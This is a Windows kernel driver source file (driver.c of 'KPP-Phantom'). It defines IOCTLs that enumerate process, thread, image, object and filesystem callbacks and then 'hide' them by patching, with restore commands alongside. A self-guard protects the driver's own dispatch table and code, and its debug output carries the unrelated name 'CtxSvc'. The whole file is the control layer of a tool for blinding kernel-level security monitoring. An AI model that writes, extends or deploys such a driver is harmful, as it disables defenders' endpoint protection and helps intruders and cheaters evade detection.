/*
 * KPP-Phantom - driver.c
 *
 * WDM control device: DriverEntry, unload, IRP dispatch and the IOCTLs defined
 * in kpp_ioctl.h.
 *
 * The ENUM_* IOCTLs are read-only. The HIDE_* / RESTORE_* IOCTLs neutralise
 * callbacks (see hide.c). guard.c keeps this driver out of every enumerable
 * callback registry and guards its own IRP dispatch / device / code surface.
 * No DKOM: the driver keeps its native module identity, its service key, its
 * on-disk image and its normal DriverObject <-> device link untouched. Unload
 * stops both watchdogs, restores every patch, then deletes the device.
 *
 * Device ACL: SYSTEM + Builtin Administrators only (SDDL_DEVOBJ_SYS_ALL_ADM_ALL).
 */
#include <ntddk.h>
#include <wdmsec.h>
#include "kpp_ioctl.h"
#include "resolve.h"
#include "callbacks.h"
#include "hide.h"
#include "guard.h"

/* Private setup-class GUID for the control device. Not an FDO. */
static const GUID g_KppDeviceClassGuid = {
    0x8f0a4e2c, 0x5d1b, 0x4c7e, { 0x9a, 0x33, 0x2b, 0x6f, 0x1c, 0x8e, 0x44, 0x21 }
};

static NTSTATUS
KppDispatchUnsupported(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_INVALID_DEVICE_REQUEST;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_INVALID_DEVICE_REQUEST;
}

static NTSTATUS
KppDispatchCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

static VOID
KppFillInfo(KPP_INFO_RESPONSE *Response)
{
    PVOID processTable;
    PVOID threadTable;
    PVOID imageTable;
    PVOID fsList;

    RtlZeroMemory(Response, sizeof(*Response));
    Response->Version = KPP_DRIVER_VERSION;
    Response->NtBuildNumber = g_KppNtBuild;
    Response->NtBase = (ULONGLONG)(ULONG_PTR)g_KppNtBase;
    Response->NtSize = (ULONGLONG)g_KppNtSize;

    processTable = (PVOID)KppGetTableAddress(KppTableProcess);
    threadTable = (PVOID)KppGetTableAddress(KppTableThread);
    imageTable = (PVOID)KppGetTableAddress(KppTableImage);
    fsList = (PVOID)KppGetTableAddress(KppTableFsList);

    Response->ProcessArray = (ULONGLONG)(ULONG_PTR)processTable;
    Response->ThreadArray = (ULONGLONG)(ULONG_PTR)threadTable;
    Response->ImageArray = (ULONGLONG)(ULONG_PTR)imageTable;
    Response->FsListHead = (ULONGLONG)(ULONG_PTR)fsList;

    if (processTable != NULL) {
        Response->Flags |= KPP_INFO_FLAG_PROCESS;
    }
    if (threadTable != NULL) {
        Response->Flags |= KPP_INFO_FLAG_THREAD;
    }
    if (imageTable != NULL) {
        Response->Flags |= KPP_INFO_FLAG_IMAGE;
    }
    if (fsList != NULL) {
        Response->Flags |= KPP_INFO_FLAG_FS_LIST;
    }

    Response->ObTypeCount = KppCountObCallbackTypes();

    Response->DriverBase = (ULONGLONG)KppGetSelfBase();
    Response->DriverSize = (ULONGLONG)KppGetSelfSize();
}

static NTSTATUS
KppDispatchDeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;
    ULONG code = stack->Parameters.DeviceIoControl.IoControlCode;
    ULONG inputLength = stack->Parameters.DeviceIoControl.InputBufferLength;
    ULONG outputLength = stack->Parameters.DeviceIoControl.OutputBufferLength;
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;
    ULONG_PTR information = 0;

    UNREFERENCED_PARAMETER(DeviceObject);

    switch (code) {
    case KPP_IOCTL_GET_INFO:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_INFO_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        KppFillInfo((KPP_INFO_RESPONSE *)buffer);
        status = STATUS_SUCCESS;
        information = sizeof(KPP_INFO_RESPONSE);
        break;

    case KPP_IOCTL_ENUM_NOTIFY:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_NOTIFY_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppEnumerateNotify((KPP_NOTIFY_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_NOTIFY_RESPONSE);
        }
        break;

    case KPP_IOCTL_ENUM_OB:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_OB_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppEnumerateOb((KPP_OB_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_OB_RESPONSE);
        }
        break;

    case KPP_IOCTL_ENUM_FS:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_FS_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppEnumerateFs((KPP_FS_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_FS_RESPONSE);
        }
        break;

    case KPP_IOCTL_HIDE_NOTIFY:
        if (inputLength != 0 && inputLength < sizeof(KPP_HIDE_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_HIDE_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        {
            KPP_HIDE_REQUEST request;
            const KPP_HIDE_REQUEST *requestPtr = NULL;

            if (inputLength != 0) {
                RtlCopyMemory(&request, buffer, sizeof(request));
                requestPtr = &request;
            }
            status = KppHideNotify(requestPtr, (KPP_HIDE_RESPONSE *)buffer);
            if (NT_SUCCESS(status)) {
                information = sizeof(KPP_HIDE_RESPONSE);
            }
        }
        break;

    case KPP_IOCTL_HIDE_OB:
        if (inputLength != 0 && inputLength < sizeof(KPP_HIDE_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_HIDE_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        {
            KPP_HIDE_REQUEST request;
            const KPP_HIDE_REQUEST *requestPtr = NULL;

            if (inputLength != 0) {
                RtlCopyMemory(&request, buffer, sizeof(request));
                requestPtr = &request;
            }
            status = KppHideOb(requestPtr, (KPP_HIDE_RESPONSE *)buffer);
            if (NT_SUCCESS(status)) {
                information = sizeof(KPP_HIDE_RESPONSE);
            }
        }
        break;

    case KPP_IOCTL_PATCH_STATUS:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_PATCH_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppHideStatus((KPP_PATCH_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_PATCH_RESPONSE);
        }
        break;

    case KPP_IOCTL_RESTORE_ALL:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_HIDE_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppHideRestoreAll((KPP_HIDE_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_HIDE_RESPONSE);
        }
        break;

    case KPP_IOCTL_RESTORE_ONE:
        if (inputLength < sizeof(KPP_RESTORE_ONE_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_HIDE_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        {
            /* Input and output share SystemBuffer under METHOD_BUFFERED:
             * copy the request out before the response overwrites it. */
            KPP_RESTORE_ONE_REQUEST request;
            RtlCopyMemory(&request, buffer, sizeof(request));
            status = KppHideRestoreOne(&request, (KPP_HIDE_RESPONSE *)buffer);
            if (NT_SUCCESS(status)) {
                information = sizeof(KPP_HIDE_RESPONSE);
            }
        }
        break;

    case KPP_IOCTL_RUNTIME_STATUS:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_RUNTIME_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        {
            KPP_RUNTIME_RESPONSE *response = (KPP_RUNTIME_RESPONSE *)buffer;
            RtlZeroMemory(response, sizeof(*response));
            KppHideFillRuntimeStatus(response);
            status = STATUS_SUCCESS;
            information = sizeof(*response);
        }
        break;

    case KPP_IOCTL_GUARD_STATUS:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_GUARD_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        KppGuardFillStatus((KPP_GUARD_RESPONSE *)buffer);
        status = STATUS_SUCCESS;
        information = sizeof(KPP_GUARD_RESPONSE);
        break;

    case KPP_IOCTL_GUARD_VERIFY:
        if (inputLength != 0) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        if (outputLength < sizeof(KPP_GUARD_RESPONSE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        if (buffer == NULL) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        status = KppGuardVerify((KPP_GUARD_RESPONSE *)buffer);
        if (NT_SUCCESS(status)) {
            information = sizeof(KPP_GUARD_RESPONSE);
        }
        break;

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = information;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

static VOID
KppDriverUnload(PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING symlinkName;

    /* Stop the self-shield first and relink the control device, then restore
     * every callback patch BEFORE this image goes away; a live patch would
     * point into freed memory and bugcheck on the next event. */
    KppGuardTeardown();
    KppHideTeardown();

    RtlInitUnicodeString(&symlinkName, KPP_SYMLINK_NAME);
    IoDeleteSymbolicLink(&symlinkName);

    if (DriverObject->DeviceObject != NULL) {
        IoDeleteDevice(DriverObject->DeviceObject);
    }
}

NTSTATUS
DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNICODE_STRING deviceName;
    UNICODE_STRING symlinkName;
    PDEVICE_OBJECT deviceObject = NULL;
    NTSTATUS status;
    ULONG i;

    UNREFERENCED_PARAMETER(RegistryPath);

    status = KppResolveInitialize(DriverObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("CtxSvc: failed to locate ntoskrnl image (0x%08X)\n", status);
        return status;
    }

    (VOID)KppCallbacksInitialize();

    status = KppHideInitialize();
    if (!NT_SUCCESS(status)) {
        DbgPrint("CtxSvc: hide engine init failed (0x%08X)\n", status);
        return status;
    }

    /* Native identity only: no loader-entry, PE-header or DriverName rewrite.
     * No device-list unlink. The driver stays a plainly visible, normally
     * linked module with zero callback registrations. */

    RtlInitUnicodeString(&deviceName, KPP_DEVICE_NAME);
    RtlInitUnicodeString(&symlinkName, KPP_SYMLINK_NAME);

    status = IoCreateDeviceSecure(DriverObject,
                                  0,
                                  &deviceName,
                                  FILE_DEVICE_UNKNOWN,
                                  FILE_DEVICE_SECURE_OPEN,
                                  FALSE,
                                  &SDDL_DEVOBJ_SYS_ALL_ADM_ALL,
                                  &g_KppDeviceClassGuid,
                                  &deviceObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("CtxSvc: IoCreateDeviceSecure failed (0x%08X)\n", status);
        return status;
    }

    deviceObject->Flags |= DO_BUFFERED_IO;
    deviceObject->Flags &= ~DO_DEVICE_INITIALIZING;

    status = IoCreateSymbolicLink(&symlinkName, &deviceName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("CtxSvc: IoCreateSymbolicLink failed (0x%08X)\n", status);
        IoDeleteDevice(deviceObject);
        return status;
    }

    for (i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++) {
        DriverObject->MajorFunction[i] = KppDispatchUnsupported;
    }
    DriverObject->MajorFunction[IRP_MJ_CREATE] = KppDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLEANUP] = KppDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = KppDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = KppDispatchDeviceControl;
    DriverObject->DriverUnload = KppDriverUnload;

    /* Own-callback / IRP self-shield: snapshots the dispatch table and code
     * pages so tampering is restored. The device stays normally linked and
     * visible; no entries are registered in any enumerable callback registry. */
    (VOID)KppGuardInstall(DriverObject, deviceObject);

    DbgPrint("CtxSvc: loaded (ntoskrnl=%p size=0x%X build=%lu)\n",
             g_KppNtBase, g_KppNtSize, g_KppNtBuild);

    return STATUS_SUCCESS;
}
